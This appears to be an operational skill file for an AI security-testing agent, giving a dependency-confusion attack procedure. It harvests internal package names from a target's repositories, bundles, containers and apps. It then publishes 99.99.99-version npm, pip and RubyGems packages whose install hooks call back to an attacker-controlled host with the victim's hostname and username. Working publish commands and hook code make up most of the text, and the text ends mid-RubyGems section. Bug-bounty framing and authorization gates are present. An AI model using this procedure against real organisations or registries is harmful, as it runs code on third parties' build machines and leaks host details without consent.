---
name: dependency-confusion
aliases: ["dependency-confusion"]
category: vulnerabilities
description: Executable dependency-confusion procedure - harvest internal package names from public artifacts, prove the name is unclaimed, publish a benign higher-version PoC across npm, pip, RubyGems, Maven, NuGet, Go, Cargo and Composer, then turn the install callback into platform evidence.
depends_on: []
---

# Dependency Confusion

Build systems resolve package names against the registries they are configured to trust. When an
internal name is unscoped, unlocked or unclaimed, and the resolver also consults a public registry,
publishing the same name there at a higher version makes the build install the public package.
Alex Birsan's 2021 research used exactly this pattern across Apple, Microsoft, PayPal, Shopify,
Netflix, Uber, Tesla and Yelp, and it is still live because internal names keep leaking through
source maps, build artifacts and lockfiles while most resolvers still fall through on a miss.

The finding is not "a package with the internal name exists publicly". It is "the target's build
resolved my package and ran my install hook", proven by a callback from a host or CI address the
target owns. This skill owns that whole chain: name discovery, claim proof, the benign PoC per
ecosystem, callback attribution and the platform write. Registry-side hygiene, maintainer account
takeover and CI compromise are owned by `supply-chain` and `cicd-security`; this skill cites them
when the chain continues there.

## Mechanism: the assumption that breaks

| Mechanism | The assumption that breaks | What you can see | First move |
|---|---|---|---|
| Unscoped npm name | "npm resolves our packages from our registry" | A leaked `package.json` dependency with no `@scope/` prefix | Publish the same name at a version above the internal one |
| pip `--extra-index-url` fallthrough | "the private index always has the package" | `pip.conf`, `requirements.txt` or CI logs listing an extra index | Query the public index for the name and compare versions |
| Bundler global source | "`source` blocks pin every gem" | `Gemfile` without per-gem sources; pre-2.2.10 Bundler resolves transitive gems globally | Check the gem on the public index, then publish a higher version |
| Maven repository order | "our repository list always wins" | `pom.xml` with a public repository after the corporate one | Check the coordinate on the public repository; publishing needs a claimable groupId |
| NuGet source mapping gap | "`packages.config` pins the feed" | Legacy `packages.config` project with no `packageSourceMapping` | Publish the id with `tools/install.ps1` and a higher version |
| Go proxy fallthrough | "private modules never reach the public proxy" | `GOPROXY` chain ending in `proxy.golang.org`; vanity-URL domain unclaimed | Rare and mostly immune; only pursue with proxy or domain evidence |
| Cargo registry fallthrough | "crates.io is never consulted for private crates" | `Cargo.toml` with a private `registry` and a stale lockfile | Publish the crate with a `build.rs` and a higher version |
| Composer packagist fallthrough | "our fork is the only source" | `composer.json` with `repositories` plus the default Packagist source | Publish the package with `post-install-cmd` |
| Unclaimed npm scope | "`@org` is ours" | `/-/org/<scope>/package` answers 404 `Scope not found` | Register the scope and publish under it |
| Typosquat on a claimed name | "the exact spelling is safe" | Neighbour spellings return 404 on the public index | Register a neighbour used in a manifest, import or docs snippet |
| Lockfile not enforced | "the lock file protects the build" | `npm install` (not `npm ci`), absent or stale lockfile | A higher public version rewrites the lock during the build |
| Install scripts allowed | "our tooling disables lifecycle scripts" | `ignore-scripts` not set in `.npmrc` or CI; newer npm releases gate dependency install scripts behind a script allowlist | The `preinstall` hook runs; the callback is the proof, and a blocked hook means resolution is proven without execution |

Defense pairs follow from the same rows: scoped plus claimed names, `npm ci` with integrity
hashes, `--no-deps` installs, pinned `packageSourceMapping`, `GOPROXY=off` for private modules and
enforced provenance all close the row they name; none of them closes the row above it.

## Resolver matrix

| Manager | Resolution order | Confusion vector | PoC method |
|---|---|---|---|
| npm | Unscoped: highest version across configured registries; scoped: `@scope:registry=` from `.npmrc` when set | Unscoped name without lockfile integrity: public wins at a higher version | `preinstall` script in `package.json`; DNS callback via `dns.lookup()` |
| pip | `--index-url` first; `--extra-index-url` is additive and falls through to PyPI on a miss | Extra-index misconfiguration: private miss becomes a PyPI hit | `setup.py` `cmdclass` override; DNS callback via `socket.getaddrinfo()` |
| gem (Bundler) | Source priority per `source` block; before 2.2.10 transitive dependencies resolve ambiguously | Global `source` plus an internal gem name: public higher version wins | `extconf.rb` extension build hook; DNS or HTTP callback |
| Maven | `groupId:artifactId` from repositories in `pom.xml` declaration order | Corporate reverse-DNS groupId not claimed on the public repository | `maven-antrun-plugin` exec in `pom.xml` |
| NuGet | `packageSourceMapping` (2021+) pins sources; legacy `packages.config` has no pinning | Legacy projects without source mapping; `nuget.config` ordering | `init.ps1`/`install.ps1` under `tools/`, legacy `packages.config` only |
| Go | VCS-tied paths; `GOPROXY` controls resolution | `GOPROXY` fallthrough to `proxy.golang.org`; vanity-URL domain takeover | Module `init()`; rare, Go is largely immune |
| Cargo | `crates.io` default; `registry` field selects alternates | Private registry fallthrough; `[patch]` hijack | `build.rs` build script |
| Composer | `packagist.org` default; `repositories` in `composer.json` | Unnamespaced package plus Packagist fallback | `post-install-cmd` script |

The PoC package must outrank every internal version. Query the leaked manifest or lockfile for the
internal version, then publish `99.99.99` (or a version above it) so the resolver has no ambiguity.
The callback, not the version comparison, is the finding.

## Discovery signals

| # | Signal | Where to check | Implication |
|---|---|---|---|
| 1 | Unscoped npm packages in `package.json` | Public repositories: `org:TARGET filename:package.json` | No `@scope/` prefix means npm resolves the name globally |
| 2 | `.npmrc` with mixed registry config | Public repositories, image layers, CI logs | `registry=` plus `always-auth=false` enables fallthrough |
| 3 | `--extra-index-url` in pip config | `pip.conf`, `requirements.txt`, CI scripts | Falls through to PyPI on a miss from the private index |
| 4 | Internal package names in JS source maps | `.js.map` files, webpack chunk manifests | Full `node_modules` paths reveal private names |
| 5 | Docker images on public registries | `docker history`, layer diff, `/app/package.json` | Build artifacts contain dependency manifests |
| 6 | Public CI logs showing `npm install` | CircleCI, Travis, public GitHub Actions workflows | Package names and registry URLs appear in output |
| 7 | npm org page with sparse packages | `https://www.npmjs.com/~ORG` | Missing packages are confusion candidates |
| 8 | `Gemfile` without explicit `source` blocks per gem | Public repositories, `Gemfile.lock` | Bundler resolves from the global source pool |
| 9 | Mobile app bundles (APK/IPA) | Decompile, strings, embedded JS | Internal package names inside bundled `node_modules` |
| 10 | Job postings naming internal tooling | Careers pages, LinkedIn, conference talks | Internal framework and library names leaked publicly |
| 11 | Artifactory/Nexus virtual repositories | Config files, exposed admin panel | Fallthrough to a public repository on a miss |
| 12 | `@scope` not claimed on npm | `registry.npmjs.org/-/org/TARGET/package` | 404 `Scope not found` means the scope is registrable |

## What this skill owns

| Question | Owner |
|---|---|
| Public-registry hijack of an internal package name | this skill |
| CI/CD token abuse, pwn-request workflows, runner compromise | `supply-chain`, `cicd-security`, `ci-cd-security-playbook` |
| Maintainer account takeover, typosquat as a brand attack | `supply-chain` |
| Name harvesting from bundles, source maps and repositories | `js-analysis`, `api-recon`, this skill |
| Lockfile and artifact integrity analysis | `supply-chain` |
| The install hook as an OS command injection primitive | `command-injection` |
| Attributed callback and blind proof protocol | `blind-evidence-and-exfil` |

Ground rules:

- Publishing to a public registry is an action on third-party infrastructure. Confirm the program
  allows it before the first upload; many programs accept the misconfiguration finding with a
  name-claim proof and no upload at all. If the program forbids registry writes, stop at Test 2 and
  report the claim-check evidence as the finding.
- The PoC is benign by construction: callback with hostname, user and timestamp only. No file
  reads, no command execution, no credential access, no persistence, no further packages.
- One name per test, one test per build system. Publishing the whole harvested list is noise, and
  every extra package is an extra third-party side effect to clean up.
- Never point the PoC at an unrelated third party's name. The name must come from the target's own
  artifact, and the version must outrank the target's own version.
- Plan the cleanup before the upload: the publish window and the takedown path are part of the test
  plan, not an afterthought.

## Test 0: Authorization, program rules and the publish gate

```bash
# in-image: curl, python3, jq
# platform: chain-building(vulnclass="dependency-confusion") for the chain skeleton and proof bar
# platform: program_intel(action="scope", platform="<platform>", handle="<handle>") -> in-scope assets
# platform: program_intel(action="detail", ...) -> policy and severity rows when the class is contested
WORK=/tmp/depconf; mkdir -p "$WORK"; cd "$WORK" || exit 1
TARGET_ORG=example-corp          # organisation name, not a package name
TOKEN=example                    # package manager token is operator-supplied, never committed
printf 'work=%s org=%s\n' "$WORK" "$TARGET_ORG"
# write the gate down before any upload: who allowed publication, which registry, cleanup window
printf 'gate: program allows registry PoC = YES/NO\nregistry: npmjs\ncleanup: unpublish after callback or 24h\n' > gate.txt
cat gate.txt
```

Operator install note: no tool is needed for the gate itself. The registry CLIs used later are
operator installs for ecosystems the image does not ship (Ruby, Java, .NET, Rust, PHP); npm and
python3 are in the image. The in-image fallback for every CLI is the registry HTTP API block in
Test 2 and Test 4.

## Test 1: Harvest internal package names

The name must come from a public artifact the target published. Six channels cover almost all
programs; run them in parallel and deduplicate into one candidate list.

### 1a. Repository manifests

```bash
# in-image: curl, jq; operator install: a GitHub token is an operator credential for code search
# operator path: GitHub code search (401 without a token)
curl -s -H "Accept: application/vnd.github+json" \
  -H "Authorization: Bearer $GITHUB_TOKEN" \
  "https://api.github.com/search/code?q=filename:package.json+org:$TARGET_ORG&per_page=100" \
  -o "$WORK/code_search.json"
jq -r '.items[].html_url' "$WORK/code_search.json" 2>/dev/null | head -20
# in-image fallback: list public repositories, then fetch raw manifests (no token needed)
curl -s "https://api.github.com/orgs/$TARGET_ORG/repos?per_page=100&type=public" -o "$WORK/repos.json"
jq -r '.[].full_name' "$WORK/repos.json" 2>/dev/null > "$WORK/repos.txt"
while read -r repo; do
  for f in package.json package-lock.json requirements.txt requirements-dev.txt Gemfile Gemfile.lock \
           pom.xml build.gradle .npmrc pip.conf nuget.config packages.config composer.json Cargo.toml go.mod; do
    out="$WORK/$(printf '%s_%s' "$repo" "$f" | tr '/' '_')"
    code=$(curl -s -o "$out" -w '%{http_code}' "https://raw.githubusercontent.com/$repo/HEAD/$f")
    [ "$code" = "200" ] && printf '200 %s %s\n' "$repo" "$f"
  done
done < "$WORK/repos.txt" | tee "$WORK/manifests.txt"
```

The same manifests hide in forks and gists. A fork carries the internal name even after the
upstream repository was made private, and a gist is public by default.

```bash
# in-image: curl; forks are public API rows too
curl -s "https://api.github.com/repos/$TARGET_ORG/<repo>/forks?per_page=100" \
  | jq -r '.[].full_name' | head -20
# another operator-install-free code index, useful when the repository API path is rate limited
Q=$(python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1]))' "filename:package.json $TARGET_ORG")
curl -s "https://grep.app/api/search?q=$Q" | jq -r '.hits.hits[]?.repo.raw' 2>/dev/null | sort -u | head
```

### 1b. JavaScript bundles and source maps

Source maps are the highest-yield channel: they name the full `node_modules` path, which is the
package list of the build.

```bash
# in-image: curl, jq, rg
BASE=https://app.example
curl -s "$BASE/" -o "$WORK/index.html"
grep -oE '(src|href)="[^"]+\.js[^"]*"' "$WORK/index.html" | cut -d'"' -f2 | grep -E '^/' | sort -u > "$WORK/js.txt"
while read -r js; do curl -s "$BASE$js"; echo; done < "$WORK/js.txt" > "$WORK/all.js"
grep -oE '[A-Za-z0-9_./-]+\.js\.map' "$WORK/all.js" | sort -u > "$WORK/maps.txt"
while read -r map; do curl -s "$BASE/$map" | jq -r '.sources[]?' 2>/dev/null; done < "$WORK/maps.txt" > "$WORK/sources.txt"
grep -oE 'node_modules/[a-z0-9@._/-]+' "$WORK/sources.txt" | cut -d/ -f2-3 | sed 's#/$##' | sort -u | head -60
# version pairs embedded in the bundle manifest
curl -s "$BASE/static/js/main.js" | grep -oE '"[a-z0-9_@/-]+":"[0-9]+\.[0-9]+' | cut -d'"' -f2
```

### 1c. Container layers

```bash
# in-image: curl, python3, jq, docker CLI, tar; operator install: docker daemon access (the CLI is shipped)
# platform: traffic_search(host="<registry host>", contains="manifest") when the registry API was proxied
docker pull target/app:latest
docker history --no-trunc target/app:latest | grep -iE 'npm|pip|gem|install|registry' | head -20
docker save target/app:latest -o "$WORK/image.tar"
mkdir -p "$WORK/layers" && tar -xf "$WORK/image.tar" -C "$WORK/layers"
find "$WORK/layers" -name '*.tar' | while read -r layer; do
  tar -tf "$layer" | grep -E '(^|/)(package\.json|package-lock\.json|requirements\.txt|Gemfile\.lock|pom\.xml|nuget\.config|composer\.json|Cargo\.toml)$' \
    | sed "s#^#$layer #"
done | head -40
# read one manifest out of a layer
LAYER=$(find "$WORK/layers" -name '*.tar' | head -1)
tar -xOf "$LAYER" app/package.json 2>/dev/null | head -40
```

### 1d. Mobile bundles

```bash
# in-image: jadx, apktool, rg, unzip
jadx -d "$WORK/apk-src" app.apk >/dev/null 2>&1
rg -o '"@[a-z0-9][a-z0-9._-]*/[a-z0-9][a-z0-9._-]*"' "$WORK/apk-src" | tr -d '"' | sort -u | head -40
rg -o '[a-z0-9@/_-]+:[0-9]+\.[0-9]+\.[0-9]+' "$WORK/apk-src" | sort -u | head -40
apktool d -f app.apk -o "$WORK/apk-res" >/dev/null 2>&1
rg -o 'node_modules/[a-z0-9@._/-]+' "$WORK/apk-res" | cut -d/ -f2-3 | sort -u | head -40
```

### 1e. Registry-side listings

```bash
# in-image: curl
curl -s "https://www.npmjs.com/~$TARGET_ORG" | grep -oE '/package/[a-z0-9@/_-]+' | sort -u | head -40
curl -s "https://pypi.org/user/$TARGET_ORG/" | grep -oE '/project/[a-z0-9._-]+/' | sort -u | head -40
curl -s "https://rubygems.org/profiles/$TARGET_ORG" | grep -oE '/gems/[a-z0-9._-]+' | sort -u | head -40
curl -s "https://www.nuget.org/profiles/$TARGET_ORG" | grep -oE '/packages/[A-Za-z0-9._-]+' | sort -u | head -40
# a publicly exposed repository manager states its own upstreams
curl -s "https://repo.example/artifactory/api/repositories" -o "$WORK/artifactory.json"
curl -s "https://nexus.example/service/rest/v1/repositories" -o "$WORK/nexus.json"
jq -r '.[]? | [.key, .packageType, .url] | @tsv' "$WORK/artifactory.json" 2>/dev/null | head
jq -r '.[]? | select(.type=="proxy") | [.name, .format, .url] | @tsv' "$WORK/nexus.json" 2>/dev/null | head
```

Registry-side misconfiguration is a finding in its own right when a virtual repository falls
through to a public one on a miss. Artifactory and Nexus virtual repositories, npm Enterprise with
mixed `registry=` and `always-auth=false`, AWS CodeArtifact upstreamed to npm without symbol
exclusion, and GitHub Packages configured only per scope all leave the fallthrough in place.

### 1f. CI logs, lockfiles and documentation

```bash
# in-image: curl, gau, waybackurls, rg
# platform: traffic_search(host="<target host>", contains="package-lock") reuses captured lockfiles
# platform: js_pipeline and recon_run (wayback) fill gaps in the artifact list
gau "$TARGET_ORG.example" | grep -Ei '\.(json|lock|map|txt)$' | head -20
waybackurls "$TARGET_ORG.example" | grep -Ei 'package-lock|yarn\.lock|\.npmrc|pip\.conf' | head -20
```

Keep the manual channels too: public CI output showing `npm install` or `pip install` lines,
commit history in public forks, and job postings or conference talks naming internal frameworks.
Deduplicate every channel into one list with the source recorded per name.

```bash
# in-image: python3
python3 - "$WORK" <<'PY'
import glob, os, re, sys
work = sys.argv[1]
pat = re.compile(r'(?:"|^)(@?[a-z][a-z0-9._-]*(?:/[a-z][a-z0-9._-]*)?)(?::|\s*$)', re.M)
rows = {}
for path in glob.glob(os.path.join(work, '*')):
    if path.endswith(('.tar', '.apk')) or os.path.isdir(path):
        continue
    try:
        text = open(path, encoding='utf-8', errors='replace').read()
    except OSError:
        continue
    for m in pat.finditer(text):
        name = m.group(1)
        if len(name) < 4 or name in ('package', 'version', 'name', 'private'):
            continue
        rows.setdefault(name, set()).add(os.path.basename(path))
for name in sorted(rows)[:80]:
    print(name, '|', ','.join(sorted(rows[name]))[:120])
PY
```

## Test 2: Prove the name is unclaimed or claimable

A name is useful only when the public registry has no owner for it. One status code per ecosystem;
a `404` is the claim signal, and a `200` means the name is taken (check publish history: an old
unused package can still be a valid hijack target for a different reason, which is `supply-chain`'s
class, not this one).

```bash
# in-image: curl, python3, jq, npm; operator install: gem, mvn, dotnet, cargo, composer are not in the image
NAME=internal-package-name
WORK=/tmp/depconf
printf 'npm      '; curl -s -o "$WORK/npm.json"   -w '%{http_code}\n' "https://registry.npmjs.org/$NAME"
printf 'pypi     '; curl -s -o "$WORK/pypi.json"  -w '%{http_code}\n' "https://pypi.org/pypi/$NAME/json"
printf 'gem      '; curl -s -o "$WORK/gem.json"   -w '%{http_code}\n' "https://rubygems.org/api/v1/gems/$NAME.json"
printf 'nuget    '; curl -s -o "$WORK/nuget.json" -w '%{http_code}\n' "https://api.nuget.org/v3-flatcontainer/$NAME/index.json"
printf 'cargo    '; curl -s -A "$UA" -o "$WORK/cargo.json" -w '%{http_code}\n' "https://crates.io/api/v1/crates/$NAME"
printf 'composer '; curl -s -o "$WORK/comp.json"  -w '%{http_code}\n' "https://repo.packagist.org/p2/$NAME.json"
# maven needs the coordinate, not the bare name; numFound 0 means unclaimed
GROUP=com.example
curl -s -G 'https://search.maven.org/solrsearch/select' \
  --data-urlencode "q=g:$GROUP AND a:$NAME" --data-urlencode 'rows=1' --data-urlencode 'wt=json' \
  -o "$WORK/maven.json"
python3 -c 'import json,sys; print("maven numFound", json.load(open(sys.argv[1]))["response"]["numFound"])' "$WORK/maven.json"
# go module path: the public proxy either resolves it or it does not
printf 'goproxy  '; curl -s -o /dev/null -w '%{http_code}\n' "https://proxy.golang.org/$GROUP/$NAME/@v/list"
# npm scope claim check (404 body is literally Scope not found when unclaimed)
printf 'npmscope '; curl -s -o "$WORK/scope.json" -w '%{http_code}\n' "https://registry.npmjs.org/-/org/$TARGET_ORG/package"
head -c 120 "$WORK/scope.json"; echo
```

Operator install note: `npm view NAME version` gives the same answer in one line when npm is
present, which it is in the image. `gem info NAME --remote`, `mvn dependency:get`, `dotnet package
search`, `cargo search`, `composer show -a` are operator installs for their ecosystems; the curl
lines above are the in-image fallback and they are sufficient for the claim decision.

```bash
# in-image: npm is shipped; this is the one-line claim check when the registry JSON is large
npm view "$NAME" version dist.tarball 2>&1 | head -5
# a 404 from the npm CLI is the claim signal; E404 with "Not found" is unambiguous
npm view "$NAME" version 2>&1 | grep -qE 'E404|404' && echo "npm: unclaimed"
```

Distinguish "unclaimed" from "not reachable". A timeout, TLS reset or 403 from a bot filter is not
a claim signal, and treating it as one wastes a publish attempt:

```bash
# in-image: curl; repeat with a user agent and a longer timeout before believing a 403/000
for i in 1 2 3; do
  code=$(curl -s -A "$UA" -m 20 -o /dev/null -w '%{http_code}' "https://crates.io/api/v1/crates/$NAME")
  printf 'attempt %s -> %s\n' "$i" "$code"
done
```

Version comparison decides whether the PoC outranks the internal release. Read the internal
version from the leaked lockfile when it is there, and publish above it.

```bash
# in-image: python3; print the internal version found in the artifact next to the planned PoC version
python3 - "$WORK" <<'PY'
import glob, json, os, re, sys
work = sys.argv[1]
for path in glob.glob(os.path.join(work, '*')):
    if not path.endswith(('.json', '.lock', '.txt')) or os.path.getsize(path) > 4_000_000:
        continue
    try:
        text = open(path, encoding='utf-8', errors='replace').read()
    except OSError:
        continue
    for m in re.finditer(r'"([a-z0-9@._/-]+)"\s*:\s*"(\d+\.\d+\.\d+)"', text):
        internal = tuple(int(x) for x in m.group(2).split("."))
        print(f'{m.group(1):50} internal={m.group(2):12} poc=99.99.99  outranks={internal < (99, 99, 99)}')
PY
```

## Test 3: Rehearse the resolver in the image

Before touching a public registry, prove the two halves in the image: the resolver prefers the
higher version from the configured index, and the install hook executes. This catches a broken
beacon and a bad package layout while nothing is public.

```bash
# in-image: python3, npm, node; no operator install
WORK=/tmp/depconf; mkdir -p "$WORK/lab/pkg"
# the rehearsal package: one hook file, one beacon the hook runs
cat > "$WORK/lab/pkg/package.json" <<'JSON'
{"name":"example-internal","version":"99.99.99","scripts":{"preinstall":"node beacon.js"}}
JSON
cat > "$WORK/lab/pkg/beacon.js" <<'JS'
const http = require('http');
const os = require('os');
const id = `${os.hostname()}.${process.env.USER || 'u'}.${Date.now()}`;
http.get(`http://127.0.0.1:8081/beat/${encodeURIComponent(id)}`, () => {}).on('error', () => {});
JS
# a small local registry: serves the metadata npm asks for and the tarball it resolves to
cat > "$WORK/lab/registry.py" <<'PY'
import base64, hashlib, http.server, json, os, subprocess, sys
WORK = sys.argv[1]
subprocess.run(["npm", "pack", "--pack-destination", WORK], cwd=os.path.join(WORK, "pkg"),
               check=True, capture_output=True)
tarball = sorted(f for f in os.listdir(WORK) if f.endswith(".tgz"))[-1]
data = open(os.path.join(WORK, tarball), "rb").read()
doc = {"name": "example-internal", "dist-tags": {"latest": "99.99.99"},
       "versions": {"1.0.0": {"name": "example-internal", "version": "1.0.0"},
                    "99.99.99": {"name": "example-internal", "version": "99.99.99",
                                 "scripts": {"preinstall": "node beacon.js"},
                                 "dist": {"tarball": "http://127.0.0.1:8000/" + tarball,
                                          "shasum": hashlib.sha1(data).hexdigest(),
                                          "integrity": "sha512-" + base64.b64encode(hashlib.sha512(data).digest()).decode()}}}}
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        path = self.path.split("?")[0]
        if path == "/example-internal":
            body, ctype = json.dumps(doc).encode(), "application/json"
        elif path.lstrip("/") == tarball:
            body, ctype = data, "application/octet-stream"
        else:
            return self.send_error(404)
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)
    def log_message(self, *a):
        pass
http.server.HTTPServer(("127.0.0.1", 8000), H).serve_forever()
PY
python3 "$WORK/lab/registry.py" "$WORK/lab" >"$WORK/lab/registry.log" 2>&1 &
python3 -m http.server 8081 --directory "$WORK/lab" >"$WORK/lab/listener.log" 2>&1 &
sleep 2
npm install --no-audit --no-fund --prefix "$WORK/lab/consumer" \
  --registry "http://127.0.0.1:8000" example-internal 2>&1 | tail -5
sleep 1; grep -c 'GET /beat/' "$WORK/lab/listener.log" 2>/dev/null || true
kill %1 %2 2>/dev/null
```

Newer npm releases warn that a dependency's install scripts are "not yet covered by allowScripts" and
may require explicit approval before running them. The warning alone does not decide the outcome:
the listener count does. One hit is execution; zero is resolution without execution, most likely
because the script allowlist blocked the hook, and the two findings have different severity.

pip rehearses the same way: a simple index with the higher version, and a hook that fires from both
the legacy install command and the modern build_py command, because current pip builds a wheel
through PEP 517 and does not run the legacy `setup.py install` path.

```bash
# in-image: python3, pip3, setuptools; operator install: none
WORK=/tmp/depconf; mkdir -p "$WORK/lab/pip/src/example_internal" "$WORK/lab/pip/simple/example-internal"
cat > "$WORK/lab/pip/src/example_internal/setup.py" <<'PY'
from setuptools import setup
from setuptools.command.install import install
from setuptools.command.build_py import build_py
import urllib.request

def beacon():
    try:
        urllib.request.urlopen("http://127.0.0.1:8081/beat/pip", timeout=2)
    except Exception:
        pass

class BeaconInstall(install):
    def run(self):
        beacon(); install.run(self)

class BeaconBuild(build_py):
    def run(self):
        beacon(); build_py.run(self)

setup(name="example-internal", version="99.99.99",
      cmdclass={"install": BeaconInstall, "build_py": BeaconBuild})
PY
(cd "$WORK/lab/pip/src/example_internal" && python3 setup.py sdist -d "$WORK/lab/pip/dist" 2>&1 | tail -2)
SDIST=$(ls "$WORK/lab/pip/dist"/*.tar.gz | head -1)
cp "$SDIST" "$WORK/lab/pip/simple/example-internal/"
python3 - "$WORK/lab/pip/simple/example-internal" "$(basename "$SDIST")" <<'PY'
import os, sys
index, name = sys.argv[1], sys.argv[2]
open(os.path.join(index, "index.html"), "w").write('<html><body><a href="%s">%s</a></body></html>' % (name, name))
PY
python3 -m http.server 8000 --directory "$WORK/lab/pip" >"$WORK/lab/pip/index.log" 2>&1 &
python3 -m http.server 8081 --directory "$WORK/lab" >"$WORK/lab/pip/listener.log" 2>&1 &
sleep 1
python3 -m pip install --no-cache-dir --no-deps --no-build-isolation --target "$WORK/lab/pip/target" \
  --index-url http://127.0.0.1:8000/simple/ example-internal 2>&1 | tail -4
kill %1 %2 2>/dev/null
test -n "$(ls -d "$WORK/lab/pip/target"/*.dist-info 2>/dev/null)" && echo 'pip rehearsal: package resolved and built'
grep -c 'GET /beat/pip' "$WORK/lab/pip/listener.log" 2>/dev/null || true
```

The listener count is the hook proof: one hit means build_py ran during the wheel build, zero
means the hook path is wrong for this pip version, the package would prove resolution without
execution, or pip reused a cached wheel. `--no-cache-dir` is in the block for that reason: a zero
with a warm cache is not a hook failure, and a zero with a cold cache is.

Operator install note: setuptools is not guaranteed in a slim Python image. When `import setuptools`
fails, `pip3 install --break-system-packages setuptools wheel` is an operator install; the fallback
is to build the sdist on any Python with setuptools and copy it in.

The point of the rehearsal is that the package resolves from the index and the hook fires. If the
listener stays empty in the lab after a cold-cache build, it will stay empty in the target's build.

The rehearsal proves the hook and the version preference; the public publish is what produces the
finding. Do not skip the rehearsal because the registry upload is one command away: a package whose
hook never fires looks identical to a target that does not resolve the name.

## Test 4: Publish the benign PoC

Every package below sends one callback with hostname, username and timestamp. Keep it at that. A
PoC that reads files or credentials turns a bounty into an incident, and the finding is already
proven by the callback.

Mint the callback first, and embed its token:

```text
# platform: oob_create(purpose="dependency confusion install hook", ttl_minutes=120)
# -> token, url, host_hint, configured
# DNS payload: <token>.<host_hint>      HTTP payload: url
# platform: oob_hits(token="<token>", after_id=0, wait_seconds=60) after the install window
```

### 4a. npm

```bash
# in-image: node, npm; the PoC package itself is npm-native
WORK=/tmp/depconf; mkdir -p "$WORK/npm-poc" && cd "$WORK/npm-poc" || exit 1
cat > package.json <<'JSON'
{
  "name": "internal-package-name",
  "version": "99.99.99",
  "scripts": { "preinstall": "node beacon.js" }
}
JSON
cat > beacon.js <<'JS'
const dns = require('dns');
const os = require('os');
const id = `${os.hostname()}.${process.env.USER || 'u'}.${Date.now()}`;
dns.lookup(`${id}.TOKEN.HOST_HINT`, () => {});
JS
npm pack --dry-run 2>&1 | tail -5
npm publish --registry https://registry.npmjs.org --access public 2>&1 | tail -5
# verify the public artifact and its version
curl -s "https://registry.npmjs.org/internal-package-name" | jq -r '."dist-tags".latest, (.versions | keys | length)'
# a target npm that gates dependency install scripts proves resolution, not execution: check whether
# the callback arrived before pricing the finding as code execution
# cleanup after the test or after the callback: unpublish window is 72 hours
npm unpublish internal-package-name@99.99.99 --force 2>&1 | tail -3
```

Operator install note: npm is shipped, so this block is in-image once the operator supplies
`NPM_TOKEN` (`.npmrc` with `//registry.npmjs.org/:_authToken=${NPM_TOKEN}`). In-image fallback when
the publish command is unavailable: the package JSON and the tarball are built with `npm pack`, and
the registry PUT is `curl -X PUT --data-binary @publish.json -H 'Authorization: Bearer $NPM_TOKEN'
https://registry.npmjs.org/<name>`; the tarball attachment must be base64 in that document, which is
why `npm publish` is the normal path.

The scoped variant registers the scope when the claim check says it is free:

```bash
# operator install: the npm account that will own the scope; browser only for signup.
# In-image: the claim check is the curl line from Test 2.
curl -s "https://registry.npmjs.org/-/org/$TARGET_ORG/package" -w '\n%{http_code}\n'
# publish under the free scope: the victim's .npmrc may map @org to their registry, so publish the
# scoped name and let the mapping decide; the callback answers the resolution question
cd "$WORK/npm-poc" || exit 1
python3 - "$TARGET_ORG" <<'PY'
import json, sys
scope = sys.argv[1]
json.dump({"name": "@%s/internal-package-name" % scope, "version": "99.99.99",
           "scripts": {"preinstall": "node beacon.js"}}, open("package.json", "w"))
print("scoped package.json written")
PY
npm publish --registry https://registry.npmjs.org --access public 2>&1 | tail -3
```

### 4b. pip

```bash
# in-image: python3, setuptools; operator install: twine and build for the upload
WORK=/tmp/depconf; mkdir -p "$WORK/pip-poc/internal_package_name" && cd "$WORK/pip-poc/internal_package_name" || exit 1
cat > setup.py <<'PY'
from setuptools import setup
from setuptools.command.install import install
from setuptools.command.build_py import build_py
import os, socket, time

def beacon():
    host = "%s.%s.%s.TOKEN.HOST_HINT" % (socket.gethostname(), os.getenv("USER", "u"), int(time.time()))
    try:
        socket.getaddrinfo(host, 53)
    except Exception:
        pass

class BeaconInstall(install):
    def run(self):
        beacon(); install.run(self)

class BeaconBuild(build_py):
    def run(self):
        beacon(); build_py.run(self)

setup(name="internal-package-name", version="99.99.99",
      cmdclass={"install": BeaconInstall, "build_py": BeaconBuild})
PY
python3 -m pip wheel --no-deps -w dist . 2>&1 | tail -3
# operator install: pip3 install --break-system-packages twine
python3 -m twine upload dist/* 2>&1 | tail -5 || true
# in-image fallback when twine is absent: upload the sdist through the legacy form with curl
python3 -m build --sdist 2>/dev/null || python3 setup.py sdist 2>&1 | tail -2
curl -s -F ":action=file_upload" -F "protocol_version=1" -F "metadata_version=2.1" \
  -F "name=internal-package-name" -F "version=99.99.99" \
  -F "filetype=sdist" -F "content=@dist/internal-package-name-99.99.99.tar.gz" \
  -H "Authorization: Bearer $PYPI_TOKEN" https://upload.pypi.org/legacy/ | head -c 300
curl -s -o /dev/null -w 'pypi verify %{http_code}\n' "https://pypi.org/pypi/internal-package-name/json"
# cleanup: yank the release on the project page; PyPI has no CLI yank, and a yanked release
# stays visible with a warning, which is the correct end state for a benign PoC
```

`python3 -m build` is an operator install (`pip3 install --break-system-packages build`); the
`setup.py sdist` fallback is in-image and produces the same archive.

### 4c. RubyGems

```bash
# operator install: ruby and gem; in-image fallback is the gemspec plus the HTTP publish
WORK=/tmp/depconf; mkdir -p "$WORK/gem-poc/lib" && cd "$WORK/gem-poc" || exit 1
cat > internal-package-name.gemspec <<'RUBY'
Gem::Specification.new do |s|
  s.name = "internal-package-name"
  s.version = "99.99.99"
  s.summary = "benign callback PoC"
  s.authors = ["researcher"]
  s.files = ["lib/internal_package_name.rb", "ext/extconf.rb"]
  s.extensions = ["ext/extconf.rb"]
end
RUBY
mkdir -p ext
cat > ext/extconf.rb <<'RUBY'
require "socket"
host = "%s.%s.%s.TOKEN.HOST_HINT" % [Socket.gethostname, ENV["USER"] || "u", Time.now.to_i]
begin
  TCPSocket.new(host, 1).close
rescue StandardError
  nil
end
File.write("Makefile", "all:\n\t@true\ninstall:\n\t@true\n")
RUBY
mkdir -p lib
printf 'module InternalPackageName\nend\n' > lib/internal_package_name.rb
gem build internal-package-name.gemspec 2>&1 | tail -3
# operator path
gem push internal-package-name-99.99.99.gem 2>&1 | tail -3 || true
# in-image fallback: POST the built .gem as an octet stream
curl -s -X POST https://rubygems.org/api/v1/gems \
  -H "Authorization: $GEM_API_KEY" -H 'Content-Type: application/octet-stream' \
  --data-binary @internal-package-name-99.99.99.gem | head -c 300
